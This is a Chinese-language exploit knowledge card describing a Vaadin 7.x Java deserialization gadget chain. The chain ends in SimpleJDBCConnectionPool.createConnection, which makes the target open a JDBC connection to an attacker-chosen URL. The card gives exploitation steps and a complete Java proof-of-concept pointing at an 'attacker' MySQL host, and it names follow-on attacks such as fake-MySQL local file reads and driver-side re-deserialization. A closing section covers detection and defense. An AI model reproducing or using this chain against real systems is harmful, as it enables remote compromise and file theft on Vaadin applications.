---
id: web-java-deser-vaadin-sqlcontainer-simplejdbcpool-getconnection-jdbc-url
title: Vaadin 原生反序列化链 AbstractSelect.getValue → SQLContainer.containsId → TableQuery → SimpleJDBCConnectionPool.createConnection 的可控 JDBC URL 注入变体
type: scenario
domain: web
path: web/java/deserialization
technique: vaadin-sqlcontainer-tablequery-simplejdbcpool-jdbc-url-deserialization
tags:
- java
- deserialization
- vaadin
- sqlcontainer
- jdbc
- gadget-chain
- tostring-trigger
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1042
  verified_at: '2026-12-10T12:21:01+08:00'
  notes: 对照原文与9张图片核对：Tabby 查询路径 getValue→containsId→reserveConnection→createConnection 与截图一致；SimpleJDBCConnectionPool.createConnection 中 DriverManager.getConnection(connectionUri,userName,password) 与原文代码截图一致；PoC 与原文 POC_JDBC 一致且已注明原文仅验证到可控连接发起。与已验证 JNDI 卡同前链不同 sink（JDBC URL），非重复；7.7.14 为分析环境未设版本
url: /docs/web/java/deserialization/web-java-deser-vaadin-sqlcontainer-simplejdbcpool-getconnection-jdbc-url/
draft: false
kb_aliases:
- Vaadin JDBC 反序列化链
- SimpleJDBCConnectionPool createConnection
- DriverManager.getConnection 可控
- ListSelect getValue containsId 触发
- TableQuery reserveConnection JDBC
- Vaadin JNDI 链的 JDBC sink 变体
---

## 一句话结论

Vaadin 的 `PropertysetItem.toString → Property.getValue → AbstractSelect(ListSelect).getValue → SQLContainer.containsId → TableQuery.containsRowWithKey/beginTransaction → connectionPool.reserveConnection` 触发面不仅能以 JNDI sink 收尾：把 `connectionPool` 换成 `SimpleJDBCConnectionPool` 并反射写入 `connectionUri`/`userName`/`password`，链会在 `createConnection` 中执行 `DriverManager.getConnection(connectionUri, ...)`，得到一次完全由攻击者控制的 JDBC 连接发起，可续接伪 MySQL 读文件、驱动反序列化等既有 JDBC 攻击面。

## 原理

- **触发面与前半段链路**：`BadAttributeValueExpException.readObject` 对 `val` 调 `toString()`；`val` 反射写成 `PropertysetItem` 后进入其 `toString()`，遍历属性 map 调 `Property.getValue()`。Vaadin 的 `AbstractSelect`/`ListSelect` 实现 `Property`，其 `getValue()` 会对选中值执行 `items.containsId(value)`；把 `items` 换成 `SQLContainer`、`value` 换成 `RowId`、开 `multiSelect`，即进入 `SQLContainer.containsId` 的 `RowId` 分支，转到可控字段 `queryDelegate.containsRowWithKey(...)`；`queryDelegate` 设为 `TableQuery` 后，`containsRowWithKey` 在非事务状态下调用 `beginTransaction()`，进而执行 `this.connectionPool.reserveConnection()`。
- **为什么在 JDBC sink 收尾**：`connectionPool` 是 `TableQuery` 的可控字段。换成 `SimpleJDBCConnectionPool`（`JDBCConnectionPool` 的默认实现之一）后，`reserveConnection` 路径最终走到 `createConnection()`，其实现为 `DriverManager.getConnection(this.connectionUri, this.userName, this.password)`，三个字段均为实例字段，序列化前反射写入即可完全控制。
- **为什么成立**：整条链只依赖 Vaadin 自身的 UI/容器类与 JDK 的 `BadAttributeValueExpException` 触发器，不需要业务 bean、不需要 `NestedMethodProperty`、也不需要 `TemplatesImpl`；对象图全部通过字段赋值构造，反序列化不经过构造器，`TableQuery` 用无构造器实例化即可。
- **静态挖链背景**：该链由 Tabby 代码属性图挖出——先枚举 `IS_SERIALIZABLE:TRUE` 且 `CLASSNAME starts with "com.vaadin."` 的 source，查询其到 `IS_SINK` 的调用路径，命中 `lookupDataSource`/`createConnection` 两个候选，再补全 `JDBCConnectionPool#reserveConnection` 接口声明到 `SimpleJDBCConnectionPool` 实现的 `ALIAS` 关系把路径接通（否则调用图在接口方法处断链），最后按参数可控性筛出本链。
- **危害边界**：链的终点是"可控 URL 的 JDBC 连接发起"。后续能造成什么取决于目标 classpath 上的 JDBC 驱动：伪 MySQL 服务端 `LOAD DATA LOCAL INFILE` 读本地文件、MySQL Connector/J `autoDeserialize` 二次反序列化，或 H2 等驱动的 `INIT` 执行等，都需要按目标驱动另配利用端；原文只验证到链路打通与连接发起，未演示具体驱动侧利用。

## 触发条件

- 目标存在 Java 原生反序列化入口（`ObjectInputStream.readObject` 或可注入序列化流的二次反序列化点）。
- classpath 含 Vaadin 7.x（`vaadin-server`/`vaadin-shared` 与 sqlcontainer 相关类：`PropertysetItem`、`ListSelect`/`AbstractSelect`、`SQLContainer`、`TableQuery`、`RowId`、`DefaultSQLGenerator`、`SimpleJDBCConnectionPool`）。
- 过滤器黑名单未覆盖上述 Vaadin 类组合（只拦 `TemplatesImpl`/`NestedMethodProperty` 的黑名单拦不住本链）。
- 目标可出网到攻击者可控的数据库端口（或 JDBC 驱动支持的无网络利用方式）。

## 利用步骤

1. 无构造器实例化 `SimpleJDBCConnectionPool`（反射/`ReflectionFactory.newConstructorForSerialization` 均可），反射写入 `connectionUri`（攻击者 JDBC URL）、`userName`、`password`、`initialConnections` 等字段。
2. 无构造器实例化 `TableQuery`，反射写入 `primaryKeyColumns`（空 `ArrayList`）、`fullTableName`（任意表名）、`sqlGenerator`（`new DefaultSQLGenerator()`）、`connectionPool`（第 1 步的 pool）。
3. 无参构造 `SQLContainer`，反射把 `queryDelegate` 设为第 2 步的 `TableQuery`。
4. `new ListSelect()`，反射设置 `value = new RowId("id")`、`multiSelect = true`、`items = sql`。
5. `PropertysetItem.addItemProperty("key", listSelect)`，再把该 item 反射写入 `BadAttributeValueExpException.val`。
6. 序列化后投递；反序列化触发 `toString → getValue → containsId → containsRowWithKey → beginTransaction → reserveConnection → createConnection → DriverManager.getConnection(connectionUri, ...)`。
7. 在 `connectionUri` 指向的端点上按目标驱动选择后续利用（伪 MySQL 读文件/二次反序列化、H2 INIT 等）。

## PoC

```java
SimpleJDBCConnectionPool jdbc = (SimpleJDBCConnectionPool)
        ReflectionUtil.createWithoutConstructor(SimpleJDBCConnectionPool.class);
ReflectionUtil.setField(jdbc, "connectionUri", "jdbc:mysql://attacker:3306/test?...");
ReflectionUtil.setField(jdbc, "userName", "user");
ReflectionUtil.setField(jdbc, "password", "passwd");
ReflectionUtil.setField(jdbc, "initialConnections", 1);

TableQuery tableQuery = (TableQuery)
        ReflectionUtil.createWithoutConstructor(TableQuery.class);
ReflectionUtil.setField(tableQuery, "primaryKeyColumns", new ArrayList<>());
ReflectionUtil.setField(tableQuery, "fullTableName", "test");
ReflectionUtil.setField(tableQuery, "sqlGenerator", new DefaultSQLGenerator());
ReflectionUtil.setField(tableQuery, "connectionPool", jdbc);

SQLContainer sql = (SQLContainer) ReflectionUtil.createObject(
        "com.vaadin.data.util.sqlcontainer.SQLContainer", new Class[]{}, new Object[]{});
ReflectionUtil.setField(sql, "queryDelegate", tableQuery);

ListSelect listSelect = new ListSelect();
ReflectionUtil.setField(listSelect, "value", new RowId("id"));
ReflectionUtil.setField(listSelect, "multiSelect", true);
ReflectionUtil.setField(listSelect, "items", sql);

PropertysetItem item = new PropertysetItem();
item.addItemProperty("key", listSelect);

BadAttributeValueExpException bad = new BadAttributeValueExpException(0);
ReflectionUtil.setField(bad, "val", item);

SerializeUtil.deserialize(SerializeUtil.serialize(bad));
```

`connectionUri` 按目标驱动替换为具体攻击 URL；原文 PoC 中 `payloadurl` 为占位，实际利用需在对应端口架设恶意 JDBC 服务端。

## 变体与关联

- **与同触发面 JNDI 链的关系**：前五跳完全相同，仅尾部把 `connectionPool` 从 `J2EEConnectionPool`（`reserveConnection → getDataSource → lookupDataSource → InitialContext.lookup(dataSourceJndiName)`）换成 `SimpleJDBCConnectionPool`（`createConnection → DriverManager.getConnection(connectionUri, ...)`）；JNDI 变体见 [[web-java-deser-vaadin-sqlcontainer-tablequery-connectionpool-jndi]]，本卡补的是 JDBC sink 与可控连接字段。
- **与业务 bean getConnection 链的关系**：[[web-java-deser-vaadin-nestedmethodproperty-getconnection-fake-mysql-file-read]] 需要目标存在“无参 getter 内建 JDBC 连接”的业务 bean；本链纯用 Vaadin 自带类，不依赖业务代码，触发面更窄（`PropertysetItem.toString`）但可达性只取决于依赖。
- **接续利用**：可控 JDBC URL 的后续面见伪 MySQL `LOAD DATA LOCAL INFILE` 读文件、MySQL Connector/J `autoDeserialize` 二次反序列化、H2 `INIT` 等既有 JDBC 攻击卡。
- 边界：`SimpleJDBCConnectionPool` 的字段与包路径随 Vaadin 版本变化；JDK 高版本下 `BadAttributeValueExpException.val` 反射写入与过滤器策略需另行确认；目标驱动若默认禁用危险参数（如 MySQL 8 默认 `allowLoadLocalInfile=false`），需要 URL 参数配合旧驱动。

## 检测与防御

- 检测：反序列化流中出现 `com.vaadin.data.util.sqlcontainer.connection.SimpleJDBCConnectionPool`、`TableQuery`、`SQLContainer`、`ListSelect`、`PropertysetItem` 组合；`readObject` 栈上出现 `DriverManager.getConnection`；应用进程向外发起非常规数据库连接。
- 防御：对反序列化入口启用 `ObjectInputFilter` 类白名单（不要只黑名单 `TemplatesImpl`）；移除不必要的 `vaadin-sqlcontainer`；JDBC 驱动关闭危险参数（`allowLoadLocalInfile`/`autoDeserialize` 等）并限制出站数据库端口；升级 JDK 与 Vaadin 并做组件清点。
